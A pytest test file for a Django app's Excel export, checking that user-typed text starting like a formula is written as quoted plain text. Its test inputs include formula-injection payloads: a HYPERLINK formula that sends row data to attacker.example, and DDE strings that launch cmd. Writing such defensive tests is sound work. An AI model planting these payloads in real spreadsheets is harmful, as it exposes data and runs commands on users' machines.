"""Excel downloads: text a person typed must never become a formula.

Every test reads a real workbook back with openpyxl, as the office's Excel would, and looks at the type of the cell and at the XML of the sheet.
"""
import datetime
import io
import zipfile
from decimal import Decimal

import pytest
from django.utils import timezone
from openpyxl import load_workbook

from core import exports

FORMULAS = [
    '=HYPERLINK("https://attacker.example/?d="&A2&B2,"Open the record")',
    "=1+1",
    "+1+1",
    "-2+3",
    '@SUM(1+1)*cmd|" /C calc"!A0',
    "\t=1+1",
    "\r=1+1",
    "\n=1+1",
    "=cmd|' /C calc'!A0",
    "-HYPERLINK(\"x\")",
]


def sheet_of(response_or_book):
    """(the loaded sheet, the XML of the sheet) of a saved workbook."""
    book = response_or_book
    buffer = io.BytesIO()
    book.save(buffer)
    xml = zipfile.ZipFile(io.BytesIO(buffer.getvalue())).read("xl/worksheets/sheet1.xml").decode()
    return load_workbook(io.BytesIO(buffer.getvalue())).active, xml


@pytest.mark.parametrize("text", FORMULAS)
def test_text_that_would_be_a_formula_is_written_as_plain_text_with_a_quote_in_front(text):
    sheet, xml = sheet_of(exports.workbook(["Name", "Reference"], [["Asha Rao", text]]))
    cell = sheet.cell(row=2, column=2)
    assert cell.data_type == "s" and cell.value.replace("\r", "\n") == "'" + text.replace("\r", "\n")  # an XML file reads a carriage return back as a line break
    assert "<f>" not in xml and "<f " not in xml


def test_the_text_of_every_export_cell_kind_is_made_safe_not_only_plain_strings():
    rows = [[["=1+1", "fine"], {"a": "=2+2", "b": ""}, ("@x", "y"), "=3+3"]]
    sheet, xml = sheet_of(exports.workbook(["A", "B", "C", "D"], rows))
    assert [c.value for c in sheet[2]] == ["'=1+1; fine", "'=2+2", "'@x; y", "'=3+3"]
    assert "<f>" not in xml


def test_a_header_that_starts_like_a_formula_is_made_safe_too():
    """A column title comes from a question label the office designs, so it is text a person typed as well."""
    sheet, xml = sheet_of(exports.workbook(['=HYPERLINK("https://attacker.example")', "Name"], [["x", "y"]]))
    assert sheet.cell(row=1, column=1).data_type == "s" and sheet.cell(row=1, column=1).value.startswith("'=HYPERLINK")
    assert "<f>" not in xml and sheet.cell(row=1, column=2).value == "Name"


def test_ordinary_values_are_written_exactly_as_before():
    when = timezone.make_aware(datetime.datetime(2026, 11, 11, 10, 30))
    row = ["Asha Rao", "", None, 7, 3.5, Decimal("1250.50"), True, datetime.date(2026, 11, 11), when, "Dr. A. K. Sharma (Delhi)", "a=b", "x+y", "e-mail", "50% off"]
    sheet, _ = sheet_of(exports.workbook(["h"] * len(row), [row]))
    values = [c.value for c in sheet[2]]
    assert values[:2] == ["Asha Rao", None] and values[2] is None  # an empty cell stays empty
    assert values[3:7] == [7, 3.5, 1250.5, True]
    assert values[7] == datetime.datetime(2026, 11, 11) and values[8] == datetime.datetime(2026, 11, 11, 10, 30)
    assert values[9:] == ["Dr. A. K. Sharma (Delhi)", "a=b", "x+y", "e-mail", "50% off"]  # only a LEADING character matters


@pytest.mark.parametrize("text", ["+91 98765 43210", "+919876543210", "-5", "-125", "(011) 2766-7061", "011-2766 7061", "-", "+"])
def test_a_phone_number_or_a_signed_number_is_left_alone_because_nothing_in_it_can_run(text):
    sheet, xml = sheet_of(exports.workbook(["Phone"], [[text]]))
    cell = sheet.cell(row=2, column=1)
    assert cell.value == text and cell.data_type == "s" and "<f>" not in xml


@pytest.mark.parametrize("text", ["+91 98765 43210=1+1", "-5+HYPERLINK", "+1+1", "-2+3", "+91 98765 43210 @x", "=5", "-1e3"])
def test_a_number_like_text_with_anything_else_in_it_still_gets_the_quote(text):
    assert exports.safe_text(text) == "'" + text


def test_the_response_of_xlsx_response_is_a_real_workbook_with_safe_cells():
    response = exports.xlsx_response("test-export", ["Name", "Reference"], [["Asha", "=1+1"], ["Ravi", "TXN123"]], sheet="Fees")
    assert response["Content-Type"] == exports.XLSX and 'attachment; filename="test-export-' in response["Content-Disposition"]
    sheet = load_workbook(io.BytesIO(response.content))["Fees"]
    assert [[c.value for c in row] for row in sheet.iter_rows(min_row=2)] == [["Asha", "'=1+1"], ["Ravi", "TXN123"]]


def test_a_translated_text_is_checked_like_any_other():
    from django.utils.translation import gettext_lazy

    sheet, _ = sheet_of(exports.workbook(["x"], [[gettext_lazy("=1+1")]]))
    assert sheet.cell(row=2, column=1).value == "'=1+1"
